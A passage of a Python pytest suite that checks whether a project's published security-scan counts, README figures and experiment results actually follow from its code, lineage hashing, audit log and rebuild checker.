    skipped = {".venv", ".git"}
    asserts, randoms, subp_imports, subp_calls, partials = [], 0, 0, 0, 0
    sources = {}
    # Names bound from the random module, per file, so a call through an
    # alias counts the same as random.uniform(...) does.
    aliased = {}
    subp_aliased = {}
    for path in sorted(pathlib.Path(__file__).resolve().parent.parent
                       .rglob("*.py")):
        if any(part in {".venv", ".git"} for part in path.parts):
            continue
        rel_early = str(path.relative_to(
            pathlib.Path(__file__).resolve().parent.parent))
        for node in ast.walk(ast.parse(path.read_text())):
            if isinstance(node, ast.ImportFrom) \
                    and (node.module or "").split(".")[0] == "random":
                aliased.setdefault(rel_early, set()).update(
                    a.asname or a.name for a in node.names)
            # The same holds for subprocess. `from subprocess import run as
            # X` is an ImportFrom, so it is a B404 here, and `X(...)` is a
            # B603, because bandit resolves the import and raises both.
            elif isinstance(node, ast.ImportFrom) \
                    and (node.module or "").split(".")[0] == "subprocess":
                subp_aliased.setdefault(rel_early, set()).update(
                    a.asname or a.name for a in node.names)
    for path in sorted(root.rglob("*.py")):
        if any(part in skipped for part in path.parts):
            continue
        rel = str(path.relative_to(root))
        body = path.read_text()
        sources[rel] = body
        for node in ast.walk(ast.parse(body)):
            if isinstance(node, ast.Assert):
                asserts.append(rel)
            elif isinstance(node, ast.Import):
                for alias in node.names:
                    if alias.name.split(".")[0] == "subprocess":
                        subp_imports += 1
            elif (isinstance(node, ast.ImportFrom)
                  and (node.module or "").split(".")[0] == "subprocess"):
                # bandit raises B404 for this spelling too.
                subp_imports += 1
            elif (isinstance(node, ast.Call)
                  and isinstance(node.func, ast.Name)
                  and node.func.id in subp_aliased.get(rel, ())):
                subp_calls += 1
                if node.args and isinstance(node.args[0], ast.List) \
                        and node.args[0].elts:
                    first = node.args[0].elts[0]
                    if isinstance(first, ast.Constant) \
                            and isinstance(first.value, str) \
                            and "/" not in first.value:
                        partials += 1
            elif (isinstance(node, ast.Call)
                  and isinstance(node.func, ast.Name)
                  and node.func.id in aliased.get(rel, ())):
                # `from random import random as _r` then `_r()`. Bandit
                # resolves the import and raises B311; a counter that only
                # looks for an Attribute on `random` does not.
                randoms += 1
            elif (isinstance(node, ast.Call)
                  and isinstance(node.func, ast.Attribute)
                  and isinstance(node.func.value, ast.Name)):
                receiver = node.func.value.id
                if receiver == "random":
                    randoms += 1
                elif receiver == "subprocess":
                    subp_calls += 1
                    if node.args and isinstance(node.args[0], ast.List) \
                            and node.args[0].elts:
                        first = node.args[0].elts[0]
                        if isinstance(first, ast.Constant) \
                                and isinstance(first.value, str) \
                                and "/" not in first.value:
                            partials += 1
    assert asserts, "no assert statements were found at all"
    # A `# nosec` comment is invisible to an AST and decisive to bandit: it
    # suppresses the finding on its line, so the tool would report one fewer
    # while every count above stays exactly the same. There are none in the
    # tree, and one appearing has to move the prose rather than silently
    # unbalance it.
    # TOKENIZED, not grepped. This file names the marker in a comment and in
    # an assertion message, and a textual search flags the very test that
    # defines the rule. A COMMENT token is the only thing bandit honors.
    suppressed = set()
    for rel, body in sources.items():
        try:
            tokens = list(tokenize.generate_tokens(io.StringIO(body).readline))
        except (tokenize.TokenError, IndentationError, SyntaxError):
            continue
        for tok in tokens:
            if tok.type == tokenize.COMMENT \
                    and re.search(r"#\s*nosec\b", tok.string) \
                    and tok.line[:tok.start[1]].strip():
                suppressed.add(rel)
    suppressed = sorted(suppressed)
    assert not suppressed, (
        "a `# nosec` comment suppresses a bandit finding that these counts "
        "cannot see, so the published figures would be one too many: %s"
        % suppressed)

    # Flattened, because these sentences wrap and a figure that moved across
    # a line break would read as a missing figure rather than a stale one.
    security = re.sub(r"\s+", " ", (root / "SECURITY.md").read_text())
    words = {"one": 1, "two": 2, "three": 3, "four": 4, "five": 5, "six": 6,
             "seven": 7, "eight": 8, "nine": 9, "ten": 10}

    def figure(pattern, label):
        m = re.search(pattern, security)
        assert m, "SECURITY.md no longer states the %s figure" % label
        token = m.group(1)
        value = words.get(token.lower(), int(token) if token.isdigit() else None)
        assert value is not None, (
            "the %s figure is neither a word this test knows nor a number: %r"
            % (label, token))
        return value

    total = figure(r"Bandit reports (\d+) findings", "total")
    b101 = figure(r"(\d+) are B101", "B101")
    others = figure(r"The other (\d+) are not asserts", "non-assert")
    b311 = figure(r"(\w+) are B311", "B311")
    b603 = figure(r"(\w+) are B603 with (?:\w+) B404", "B603")
    b404 = figure(r"(?:\w+) are B603 with (\w+) B404", "B404")
    # `(?:is|are)`, because the figure crosses from singular to plural. A
    # pattern that encodes the grammar of one particular count stops matching
    # when the count moves, and then reports "SECURITY.md no longer states the
    # B607 figure", a claim about the document and not about the number that
    # changed.
    b607 = figure(r"(\w+) (?:is|are) B607", "B607")

    measured = {"B101": (b101, len(asserts)), "B311": (b311, randoms),
                "B404": (b404, subp_imports), "B603": (b603, subp_calls),
                "B607": (b607, partials)}
    for rule, (published, counted) in sorted(measured.items()):
        assert published == counted, (
            "SECURITY.md publishes %d %s findings and the tree holds %d"
            % (published, rule, counted))
    assert b101 + others == total, (
        "SECURITY.md itemizes %d + %d findings and totals them as %d"
        % (b101, others, total))
    assert b311 + b404 + b603 + b607 == others, (
        "the non-assert rules sum to %d and SECURITY.md calls them %d"
        % (b311 + b404 + b603 + b607, others))
    outside = sorted({f for f in asserts if not f.startswith("tests/")})
    assert not outside, (
        "SECURITY.md calls these findings the use of assert in the test "
        "suite, and these are not in the test suite: %s" % outside)


# --- rows that call their helpers instead of agreeing with them ---------
#
# consistency_problems() cross-derives every summary field it can from the
# rows beneath it, and the mutation suite defends the helpers. Neither can see
# a row whose fields are typed constants that happen to match what the helpers
# would have returned. These three break the thing being measured and require
# the published row to move.
def test_m3_the_combined_attacker_row_reads_the_self_check(monkeypatch):
    """Breaking self_check must change the row that reports it."""
    weights, rec, _, _ = common.build()
    honest = m3.combined_attacker(rec, weights)
    assert honest["self_check_detected"] is False, (
        "the fixture no longer reproduces the published 0 of 4 row"
    )
    monkeypatch.setattr(m3.lineage, "self_check",
                        lambda record: (False, "caught"))
    caught = m3.combined_attacker(rec, weights)
    assert caught["self_check_detected"] is True, (
        "the row does not read self_check, so deleting the check leaves the "
        "published value unmoved")


def test_m4_the_mismatch_row_reads_the_manifest(monkeypatch):
    """Breaking manifest comparison must change the row that reports it.

    THE MEMO IN common.build must be cleared first. The record's manifest is
    written when the model is built, so against a warm cache the record keeps
    a real manifest while the rebuild gets the patched one, the two differ,
    and the row reports a mismatch for a reason that has nothing to do with
    what is being tested.
    """
    monkeypatch.setattr(common, "_BUILT", {})
    monkeypatch.setattr(m4.scenes, "manifest",
                        lambda rows: "same-for-everything")
    row = m4.measure(0.40)
    assert row["manifest_only"]["manifest_mismatch_detected"] is False, (
        "the row reports a mismatch when every manifest is identical, so it "
        "is not comparing manifests")


def test_m5_the_direct_write_row_reads_the_audit_log(monkeypatch):
    """A write that skipped the log must change the PUBLISHED row.

    Asserting the helper here would prove nothing: the helper was never the
    problem. The row is what a reader sees, and a row of typed constants
    agrees with the helpers without consulting them. So this breaks the
    write, runs the experiment, and requires the row to move.
    """
    def row_of(result):
        return [p for p in result["paths"]
                if p["path"] == "direct write to pointer"][0]

    honest = row_of(m5.run())
    assert honest["audit_recorded"] is True and honest["audit_entries"] == 1

    reg, _ = common.new_registry()
    monkeypatch.setattr(type(reg), "direct_write",
                        lambda self, clock, v: setattr(self, "desired", v))
    silent = row_of(m5.run())
    assert silent["audit_recorded"] is False, (
        "a write that never touched the log still reads as audited, so the "
        "row is not reading the log")
    assert silent["audit_entries"] == 0


# --- the null deploy -----------------------------------------------------
def test_m2_the_null_deploy_ships_the_baseline_weights_not_just_its_metrics(
        monkeypatch):
    """The false alarm rate is only a rate if the null deploy was null.

    The row records person_recall_drop, which is read from the metrics dict
    and stays the baseline's whatever weights are handed to the fleet. A
    different model can therefore be deployed through the null case with the
    reported drop still 0.0, and "zero alerts in 48 trials" then describes a
    deploy that changed something. The identity of the deployed model is
    recorded from the weights themselves, and this asserts it.
    """
    monkeypatch.setattr(m2, "FRACTIONS", (0.0, 0.40))
    monkeypatch.setattr(m2, "FLEETS", (2,))
    monkeypatch.setattr(m2, "TRIALS", 1)
    monkeypatch.setattr(m2, "RESEEDS", (50000,))
    result = m2.run()

    baseline = trainer_model.artifact_sha(common.build()[0])
    null = [r for r in result["rows"] if not r["is_real_regression"]]
    real = [r for r in result["rows"] if r["is_real_regression"]]
    assert null and real

    assert {r["candidate_sha"] for r in null} == {baseline}, (
        "the null deploy shipped something other than the baseline model, "
        "so its alerts are not false alarms")
    assert all(r["candidate_sha"] != baseline for r in real), (
        "a corrupted deploy records the baseline model, so the row is not "
        "reading the weights that were handed to the fleet")
    assert result["null_deploy_is_the_baseline_model"] is True


def test_m2_the_published_null_deploy_flag_is_true_on_the_shipped_run():
    """The flag, read from the file the README is derived from."""
    data = json.loads((pathlib.Path(__file__).resolve().parent.parent
                       / "results" / "m2_monitoring.json").read_text())
    assert data["null_deploy_is_the_baseline_model"] is True, (
        "the published false alarm rate was measured on a deploy that "
        "changed the model")
    baseline_rows = [r for r in data["rows"] if not r["is_real_regression"]]
    assert baseline_rows, "no null rows in the published result"
    assert len({r["candidate_sha"] for r in baseline_rows}) == 1, (
        "the null rows did not all deploy the same model")


# --- what the lineage code hash actually covers --------------------------
def test_the_lineage_docstring_names_the_links_the_tuple_actually_holds():
    """Prose that lists a tuple's contents is a claim about that tuple.

    The module docstring enumerates five links in words, and those words are
    compared to LINKS: the tuple holds `artifact_sha`, so a docstring saying
    "trainer seed" would tell a reader the record pins the seed that picks the
    data when it pins a hash of the trained artifact instead.

    Matching is scoped to the enumerating sentence, and without that scope
    this test would be no evidence. The word "artifact" also appears in the
    next sentence, "a hash of the trained artifact", and "code" and "config"
    appear in ordinary prose below, so a search of the whole docstring would
    stay green with the wrong enumeration re-planted. The enumeration is one
    sentence; that sentence is what is read.
    """
    doc = (lineage.__doc__ or "").lower()
    opener = "five links."
    assert opener in doc, (
        "registry/lineage.py's docstring no longer opens its enumeration with "
        "%r, so this test cannot find the sentence it is supposed to read"
        % opener)
    after = doc[doc.index(opener) + len(opener):]
    sentence = after.split(".")[0]
    assert sentence.strip(), "the enumerating sentence is empty"
    missing = [link for link in lineage.LINKS
               if link[:-4].replace("_", " ") not in sentence
               and link.replace("_", " ") not in sentence]
    assert not missing, (
        "registry/lineage.py's docstring enumerates the links in words and "
        "does not name %s, so the prose and LINKS disagree" % ", ".join(missing))
    # The Name that would be wrong must be absent. A present-assertion is
    # satisfied by prose that ALSO says something false beside it: the
    # enumeration could name artifact AND seed. The record does not pin a
    # trainer seed.
    assert "trainer seed" not in sentence, (
        "the enumeration calls a link the trainer seed; LINKS holds "
        "artifact_sha, and the seeds are covered by the code hash")


@contextlib.contextmanager
def _edited_in_place(path, appended):
    """Edit a SHIPPED file and get it back through a signal, not just a `finally`.

    This test edits the repository it is testing, which is the only way to ask
    whether the code hash covers a file. Asserting the tuple would pass on any
    tuple. The restore is not left to a `finally` alone: Python's default
    disposition for SIGTERM terminates the process immediately, running no
    `finally`, no `atexit` and no `__exit__`, and SIGKILL cannot be caught at
    all. A pytest run stopped by a harness timeout or an OOM kill in the
    middle of this loop would leave `# touched by a test` appended to
    trainer/model.py.

    Ctrl-C is not the case this covers: SIGINT raises KeyboardInterrupt,
    which is an exception, so the `finally` always runs for it. The handler
    that follows is for the signals that are not exceptions.
    """
    original = path.read_bytes()

    def restore_and_reraise(signum, _frame):
        path.write_bytes(original)
        signal.signal(signum, signal.SIG_DFL)
        signal.raise_signal(signum)

    # SIGINT is not handled. It raises KeyboardInterrupt, which is an
    # exception, so the `finally` below runs for it, and a handler would
    # convert Ctrl-C into a hard death that pytest cannot report and that
    # runs no teardown at all. The signals worth catching are the ones that
    # are not exceptions.
    previous = {}
    for sig in (signal.SIGTERM, signal.SIGHUP):
        try:
            previous[sig] = signal.signal(sig, restore_and_reraise)
        except (ValueError, OSError):
            # Not the main thread. The `finally` is still there; this layer
            # adds to it and does not replace it.
            pass
    try:
        path.write_bytes(original + appended)
        yield
    finally:
        for sig, handler in previous.items():
            signal.signal(sig, handler)
        path.write_bytes(original)


def test_the_code_hash_covers_every_file_that_decides_the_weights():
    """The docstring says a real hash of the code that decides the weights.

    Dropping a file from that set changes no published figure, breaks no
    test, and leaves every lineage record's code hash unchanged, so M3's code
    link goes blind to the file that plants the regression while the drift
    table still reads 3 of 3. The table stays green because M3 simulates a
    moved link with a literal hash rather than by editing code.

    Asserting the tuple would pass on any tuple. This edits each file in turn
    and requires the hash to move, and requires it to move for a file that is
    NOT in the set to stay put, so the set is pinned from both sides.
    """
    root = pathlib.Path(__file__).resolve().parent.parent
    before = common.code_sha()
    assert set(common.CODE_FILES) == {"trainer/model.py",
                                      "generator/scenes.py",
                                      "experiments/common.py"}

    # The file holding the seeds must be one of them, asked of the tree
    # rather than of this list. TRAIN_SEED and TEST_SEED decide which dataset
    # the weights are fitted to and scored on, so the module that defines them
    # decides the weights as surely as the trainer does. Editing each listed
    # file proves the LIST is covered; this proves the list is not MISSING the
    # place a deciding constant actually lives. The negative case is
    # monitor/detector.py, which decides nothing.
    seed_home = pathlib.Path(
        common.__file__).resolve().relative_to(root).as_posix()
    assert seed_home in common.CODE_FILES, (
        "TRAIN_SEED and TEST_SEED decide which dataset the weights are fitted "
        "to and they live in %s, which the code hash does not cover, so a "
        "change to them moves every weight and leaves the code link still" %
        seed_home)

    for rel in common.CODE_FILES:
        with _edited_in_place(root / rel, b"\n# touched by a test\n"):
            assert common.code_sha() != before, (
                "%s decides the weights and the code hash does not cover it"
                % rel)
    assert common.code_sha() == before, "the fixture did not restore the tree"

    outside = root / "monitor" / "detector.py"
    with _edited_in_place(outside, b"\n# touched by a test\n"):
        assert common.code_sha() == before, (
            "the code hash moves on a file that does not decide the weights, "
            "so it is not the set the docstring describes")


# --- the checkers run on their green path --------------------------------
# `check_readme_numbers.cell`, `.yes` and `check_k8s_commands.resolves` can
# each return a constant without the suite noticing. The checkers notice
# (both scripts exit 1 under those constants) and CI runs them as their own
# steps, but nothing else drives either checker's success path from the
# suite. These three tests are that drive.


def test_the_deriver_reports_no_problem_against_the_shipped_tree():
    """The deriver's GREEN path, which every other deriver test avoids.

    Its siblings all doctor something and require a non-zero exit, which pins
    the failure paths and leaves the success path unentered. A rendering
    helper returning a constant, `yes()` always "yes", `cell()` always "yes",
    would leave the suite green while the deriver itself, run by hand or by
    CI, exited 1.

    It asserts the sentence and not only the exit. A main() that returned
    before checking anything also raises no SystemExit, so an exit code alone
    would be satisfied by a deriver that did nothing at all.
    """
    mod = _load_script("check_readme_numbers")
    import io, contextlib
    buf = io.StringIO()
    with contextlib.redirect_stdout(buf):
        mod.main()          # no SystemExit: any problem raises one
    out = buf.getvalue()
    assert "every derived figure is anchored in the README exactly once" in out, (
        "the deriver did not reach its own final sentence: %r" % (out[-400:],))
    assert "results/ agrees with its own rows" in out, (
        "the deriver never ran the consistency pass: %r" % (out[-400:],))


def test_the_k8s_command_check_reports_no_problem_against_the_shipped_tree():
    """The same for the manifest command check, and for the same reason.

    `resolves()` returning True makes every declared-unimplemented module "now
    exist" and the script exit 1. The test beside this one re-implements the
    rule and does not run the check, and a re-implementation cannot see a
    constant in the original.
    """
    mod = _load_script("check_k8s_commands")
    import io, contextlib
    buf = io.StringIO()
    with contextlib.redirect_stdout(buf):
        mod.main()
    out = buf.getvalue()
    assert "resolve to code in this repository" in out, (
        "the check did not reach its own final sentence: %r" % (out[-400:],))


def test_resolves_answers_the_tree_rather_than_a_constant():
    """`resolves()` asked about a module that IS here and one that is not.

    The two tests above cannot pin the FALSY direction: every module the
    manifests name is declared unimplemented today, so `resolves() -> False`
    agrees with the tree by accident and the script stays green. This asks
    the function directly, with a module this repository really does contain,
    so both answers have to be the function's own.
    """
    mod = _load_script("check_k8s_commands")
    assert mod.resolves("registry.store"), (
        "resolves() denied a module that is in this repository, so it is not "
        "reading the tree")
    assert not mod.resolves("registry.no_such_module_exists_here"), (
        "resolves() affirmed a module that is not in this repository")


# --- the checkers --------------------------------------------------------
def _deriver():
    """The figure deriver, loaded as a module so its rule can be exercised."""
    import importlib.util
    spec = importlib.util.spec_from_file_location(
        "check_readme", pathlib.Path(__file__).resolve().parent.parent
        / "scripts" / "check_readme_numbers.py")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def test_the_largest_ratio_the_deriver_reports_reads_every_m1_sweep(
        monkeypatch):
    """"The largest ratio anywhere" reads every sweep M1 publishes.

    A ratio from any of M1's sweeps that exceeds the others must become the
    figure the deriver compares with the README, the poll-interval sweep's
    included.
    """
    mod = _deriver()
    real = mod.load
    for sweep in ("fleet_size_sweep", "fleet_size_sweep_second_seed",
                  "severity_sweep", "poll_interval_sweep"):
        def load(name, sweep=sweep):
            out = real(name)
            if name == "m1_rollback.json":
                row = next(r for r in out[sweep] if r.get("ratio") is not None)
                row["ratio"] = 77.25
            return out
        monkeypatch.setattr(mod, "load", load)
        got = dict((name, value) for name, value, *_ in mod.figures())
        assert got["P1 the largest ratio measured anywhere"] == "77.25", sweep
        assert got["P1 verdict"] == "CONFIRMED", sweep


def test_the_deriver_requires_a_figure_exactly_once_and_not_at_least_once():
    """The rule the deriver's own sentence claims, checked from outside it.

    Changing `n != 1` to `n < 1` would leave the deriver printing "anchored
    in the README exactly once" while accepting a figure that appeared twice.
    The deriver self-tests that rule, but a self-test lives in the file it
    defends and the one edit that weakens the rule can weaken its test. This
    assertion lives somewhere else.
    """
    mod = _deriver()
    label, value, anchor = next(iter(mod.figures()))
    once = anchor.replace("{}", str(value)).replace("\\", "")
    assert mod.matches(once, anchor, value) == 1, (
        "the synthetic text does not match, so this test proves nothing")
    assert mod.anchored_once(once, anchor, value)
    assert not mod.anchored_once(once + " " + once, anchor, value), (
        "two occurrences accepted: the rule is at-least-once, not exactly-once")
    assert not mod.anchored_once("nothing here", anchor, value)
    assert mod.rule_self_test() == [], (
        "the deriver's own rule self-test is failing: %s"
        % mod.rule_self_test())


def test_the_deriver_exits_non_zero_when_a_figure_is_anchored_twice(tmp_path,
                                                                    capsys):
    """Through main(), because the rule and the exit code are different
    things.

    The test above pins the predicate. This one doctors a README, points the
    deriver at it and requires a non-zero exit, so a rule that is correct but
    never consulted still fails here.
    """
    mod = _deriver()
    text = mod.README.read_text()
    label, value, anchor = next(iter(mod.figures()))
    line = anchor.replace("{}", str(value)).replace("\\", "")
    assert line in text, "the anchor does not appear literally in the README"

    doctored = tmp_path / "README.md"
    doctored.write_text(text.replace(line, line + "\n" + line, 1))
    mod.README = doctored
    with pytest.raises(SystemExit) as excinfo:
        mod.main()
    assert excinfo.value.code != 0, (
        "the deriver accepted a README carrying a figure twice")
    # For the right reason. main() has four distinct non-zero exits: results
    # disagreeing with themselves, two figures guarding the same words, and
    # an anchor that cannot fail, so a bare `code != 0` is satisfied by a
    # deriver that never applied the exactly-once rule at all.
    out = capsys.readouterr().out
    assert "anchored more than once" in out, (
        "it exited non-zero, but not because the figure was anchored twice")
    # It names which figure, with the count it actually found. A report
    # that says only "some figure" cannot be told from one that lost track of
    # which figure it was reading.
    assert "%s" % label in out and "2 matches" in out, (
        "the report does not name the doctored figure and its match count")


# --- the rebuild check ---------------------------------------------------
#
# scripts/run_all.py --check is the only thing tying all the published figures
# to the code that produces them. One token changed in its comparison,
# `was.read_bytes() != was.read_bytes()`, would make it compare a file with
# itself, report that everything rebuilds byte-identically, and exit 0
# forever. The mutation suite patches run_all.main and never check, so these
# tests drive check().
def _run_all():
    """scripts/run_all.py, loaded as a module so check() can be called."""
    import importlib.util
    spec = importlib.util.spec_from_file_location(
        "run_all", pathlib.Path(__file__).resolve().parent.parent
        / "scripts" / "run_all.py")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def _shipped_payloads(root):
    """The results as they ship, parsed. They round-trip byte-identically."""
    return [(path.name, json.loads(path.read_text()))
            for path in sorted((root / "results").glob("*.json"))]


def _shipped_result_names():
    """The result files there ARE, read at collection time.

    The case list is read from the directory rather than counted by hand. A
    literal `range(N)` beside a `len(payloads) == N` guard is correct and
    fails loudly, but the repair it demands is a hand-edited number in two
    places, once per result file this repository ever gains. Reading the
    directory means a new result is guarded by the test that exists rather
    than by the one somebody remembers to widen.
    """
    return [p.name for p in sorted(
        (pathlib.Path(__file__).resolve().parent.parent
         / "results").glob("*.json"))]


def test_the_rebuild_check_passes_when_nothing_moved(monkeypatch, capsys):
    """The clean half. Without it the failing half could pass on anything."""
    mod = _run_all()
    root = pathlib.Path(__file__).resolve().parent.parent
    monkeypatch.setattr(mod, "compute", lambda: _shipped_payloads(root))
    mod.check()
    assert "rebuilds byte-identically" in capsys.readouterr().out, (
        "the rebuild check does not accept results that did not move")


@pytest.mark.parametrize("name", _shipped_result_names())
def test_the_rebuild_check_notices_a_result_that_moved(name, monkeypatch,
                                                       capsys):
    """And the half that matters: one changed byte must be refused.

    Parametrized over every result file, not just the first. A comparison
    loop truncated to `sorted(scratch.glob("*.json"))[:1]` compares
    m1_rollback.json, alphabetically first, and nothing else, leaving the
    other results unguarded. A test that always corrupts the same element
    cannot tell a loop from its first iteration.
    """
    mod = _run_all()
    root = pathlib.Path(__file__).resolve().parent.parent
    payloads = _shipped_payloads(root)
    which = [n for n, _ in payloads].index(name)

    def moved():
        out = list(payloads)
        _, payload = out[which]
        doctored = json.loads(json.dumps(payload))
        doctored["__moved_for_this_test__"] = True
        out[which] = (name, doctored)
        return out

    monkeypatch.setattr(mod, "compute", moved)
    with pytest.raises(SystemExit) as excinfo:
        mod.check()
    assert excinfo.value.code != 0, (
        "the rebuild check accepted a moved %s, so every figure derived from "
        "it rests on nothing" % payloads[which][0])
    out = capsys.readouterr().out
    assert "DO NOT FOLLOW" in out, (
        "it exited for some other reason, so this pins the wrong thing")
    assert payloads[which][0] in out, (
        "it refused the rebuild without naming %s, so it may be objecting to "
        "a different file" % payloads[which][0])


def test_every_result_file_is_a_case_of_the_rebuild_check():
    """The parametrization reads a directory, and a directory read that
    matched nothing would collect zero cases and report as a clean green
    line, a diagnostic that fails reassuringly.

    The names are compared against what the runner actually writes. A
    result the runner produces and the glob does not see is a result nothing
    is checking.
    """
    mod = _run_all()
    src = pathlib.Path(mod.__file__).read_text()
    written = sorted(set(re.findall(r'"(m\d_[a-z_]+\.json)"', src)))
    assert written, "run_all.py names no result files at all"
    assert _shipped_result_names() == written, (
        "the rebuild check is parametrized over %r and the runner writes %r"
        % (_shipped_result_names(), written))


def test_the_rebuild_check_leaves_no_scratch_tree_behind(monkeypatch):
    """It writes beside results/, so a leftover would be read as shipped.

    The Name is unique per run, so this looks for any of them. Concurrent
    checks sharing one fixed directory would let the first to finish delete
    it underneath the second, which would report a shipped result as
    drifted, a false staleness verdict from the gate that exists to detect
    staleness. A test naming a fixed path would never fire on a unique name.
    """
    mod = _run_all()
    root = pathlib.Path(__file__).resolve().parent.parent
    monkeypatch.setattr(mod, "compute", lambda: _shipped_payloads(root))
    # What this call left, not what was lying around before it. A tree leaked
    # by something else, an interrupted experiment at a shell, a killed run,
    # would otherwise fail this test for a reason that has nothing to do with
    # `check()`. The question is whether THIS call cleans up after itself.
    before = {p.name for p in root.glob(".results_rebuild*")}
    mod.check()
    after = {p.name for p in root.glob(".results_rebuild*")}
    assert not (after - before), (
        "this run left a scratch tree behind: %r" % (sorted(after - before),))
    if before:
        print("NOTE: %d scratch tree(s) were already here before this test: %r"
              % (len(before), sorted(before)))


def test_two_rebuild_checks_do_not_share_a_scratch_directory(monkeypatch):
    """Two rebuild checks do not collide on a scratch directory.

    Two of these running at once, a terminal and a review agent, sharing one
    path inside the repository would let whichever finished first remove it
    in its `finally` while the other was still comparing, and the other
    would then print

        The shipped results do not follow from this code:
          m3_lineage.json differs from the shipped file

    about a file that regenerates byte-identically.

    This pins that the directory is chosen per run, not that two real runs
    interleave, because a test that forked two four-minute rebuilds would
    never be run. It captures the path `check()` actually writes to and
    requires two calls to differ.
    """
    mod = _run_all()
    root = pathlib.Path(__file__).resolve().parent.parent
    seen = []

    real_write = mod.write

    def spy(name, payload):
        seen.append(pathlib.Path(mod.common.RESULTS).name)
        return real_write(name, payload)

    monkeypatch.setattr(mod, "compute", lambda: _shipped_payloads(root))
    monkeypatch.setattr(mod, "write", spy)
    mod.check()
    mod.check()
    assert seen, "check() wrote nothing, so this pins nothing"
    assert len(set(seen)) == 2, (
        "both runs wrote into the same scratch directory %r, so two of them "
        "at once would delete each other's evidence" % (sorted(set(seen)),))


# --- the three deriver passes that decide whether the rule is reached ----
#
# The exactly-once rule and its exit code are pinned. The three passes that
# run before it, the figure enumeration, the wrong-value self-test and the
# consistency pass, could each be replaced with `return []` while every gate
# stayed green. A deriver that silently stops deriving is this repository's
# whole argument failing without a sign, so each pass is pinned twice, once
# for doing its job and once for being consulted, which is the pair the
# exactly-once rule has.
def test_the_deriver_checks_every_figure_the_readme_says_it_does():
    """The size of the enumeration, published and checked.

    figures() could lose an entry and the deriver would print a smaller count
    and exit 0, leaving the README cell that entry guarded free to say
    anything. The number is published, so a fall in it is noticed.
    """
    mod = _deriver()
    published = re.search(r"re-derives all (\d+) figures", mod.README.read_text())
    assert published, (
        "the README no longer says how many figures the deriver checks, so "
        "the enumeration is unpinned again")
    figures = list(mod.figures())
    assert len(figures) == int(published.group(1)), (
        "the README says the deriver checks %s figures and it enumerates %d"
        % (published.group(1), len(figures)))
    # The count alone is not coverage. Replacing one entry with a duplicate of
    # another keeps the count and leaves the sentence the replaced entry
    # guarded checked by nothing, after which that sentence can say anything.
    # Two figures may share an ANCHOR: the fleet-size sweep table is written
    # once with {} standing for the whole row set, and a second seed fills the
    # same shape with different numbers. What may not repeat is a label, or an
    # anchor paired with the same value, because either means one sentence is
    # being checked twice while another is checked by nothing.
    labels = [label for label, _, _ in figures]
    pairs = [(anchor, value) for _, value, anchor in figures]
    for kind, seen in (("label", labels), ("anchor and value", pairs)):
        duplicates = sorted({x for x in seen if seen.count(x) > 1})
        assert not duplicates, (
            "two figures share a %s, so one README sentence is guarded twice "
            "and another is guarded by nothing: %s"
            % (kind, [str(d)[:60] for d in duplicates]))


def _one_weak_anchor(mod):
    """The real enumeration with one anchor appended that cannot fail.

    The weak anchor is appended and does not replace the real ones.
    rule_self_test() runs before self_test() and builds its synthetic text
    from the first figure, so replacing that one with a weakened anchor stops
    the run a pass early and pins the wrong thing. Leaving the real figures in
    front and adding the weak one at the end reaches self_test with everything
    before it still healthy.

    Read once and returned as a fixed list, because reading it lazily would
    call the very figures() this replaces.
    """
    weakened = list(mod.figures())
    label, value, _ = weakened[0]
    weakened.append((label + " (weakened)", value,
                     r"\| Total \| (?:\d+|{}) \|"))
    return lambda: weakened


def test_the_deriver_reports_an_anchor_that_cannot_fail(monkeypatch):
    """self_test must notice an anchor that matches whatever the JSON says."""
    mod = _deriver()
    text = re.sub(r"\s+", " ", mod.README.read_text())
    assert mod.self_test(text) == [], (
        "an anchor in the shipped tree already cannot fail")
    monkeypatch.setattr(mod, "figures", _one_weak_anchor(mod))
    weak = mod.self_test(text)
    assert weak, (
        "the wrong-value pass accepts an anchor that matches any number, so "
        "it is not testing the anchors at all")


def test_the_deriver_exits_non_zero_when_an_anchor_cannot_fail(monkeypatch,
                                                              capsys):
    """And main must consult it. A correct pass never called is not a check."""
    mod = _deriver()
    monkeypatch.setattr(mod, "figures", _one_weak_anchor(mod))
    with pytest.raises(SystemExit) as excinfo:
        mod.main()
    assert excinfo.value.code != 0, (
        "the deriver accepted an anchor that cannot fail")
    out = capsys.readouterr().out
    assert "ANCHORS THAT CANNOT FAIL" in out, (
        "it exited for some other reason, so this pins the wrong thing")
    # The same trap as its sibling above: without the exit, `main()` reaches
    # the anchoring pass and exits there instead.
    assert "NOT ANCHORED IN THE PROSE" not in out, (
        "the deriver carried on past the weak anchor and exited at the "
        "anchoring pass instead, so this test is satisfied by an exit it does "
        "not name")


def test_the_deriver_skips_an_unmeasured_fleet_size_row(monkeypatch):
    """An M1 sweep row with no measurement is one the rebuild may publish,
    and the consistency pass skips it and does not compare None."""
    mod = _deriver()
    real = mod.load

    def unmeasured(name):
        payload = json.loads(json.dumps(real(name)))
        if name == "m1_rollback.json":
            row = payload["fleet_size_sweep"][0]
            row.update(detect=None, converge=None, ratio=None,
                       detect_dominates=None,
                       unmeasured="no alert fired within the horizon")
        return payload
    monkeypatch.setattr(mod, "load", unmeasured)
    assert isinstance(mod.consistency_problems(), list)


def _results_that_disagree(mod):
    """load(), with one M5 summary field no README anchor reads moved by one."""
    real = mod.load

    def tampered(name):
        payload = json.loads(json.dumps(real(name)))
        if name == "m5_governance.json":
            payload["summary"]["of_those_audit_recorded"] -= 1
        return payload
    return tampered


def test_the_deriver_reports_a_summary_its_own_rows_do_not_support(monkeypatch):
    """consistency_problems must notice a summary that its rows contradict.

    The field moved here is one no README anchor covers, which is the case
    this pass exists for: the reader sees the summary, and every anchored
    figure stays right while it is wrong.
    """
    mod = _deriver()
    assert mod.consistency_problems() == [], (
        "results/ already disagrees with its own rows")
    monkeypatch.setattr(mod, "load", _results_that_disagree(mod))
    bad = mod.consistency_problems()
    assert bad, (
        "a summary field was moved away from its rows and the consistency "
        "pass reported nothing, so it cross-derives nothing")


def test_the_deriver_exits_non_zero_when_results_disagree_with_their_rows(
        monkeypatch, capsys):
    """And main must consult that one too."""
    mod = _deriver()
    monkeypatch.setattr(mod, "load", _results_that_disagree(mod))
    with pytest.raises(SystemExit) as excinfo:
        mod.main()
    assert excinfo.value.code != 0, (
        "the deriver accepted a summary its own rows do not support")
    out = capsys.readouterr().out
    assert "DISAGREES WITH ITSELF" in out, (
        "it exited for some other reason, so this pins the wrong thing")
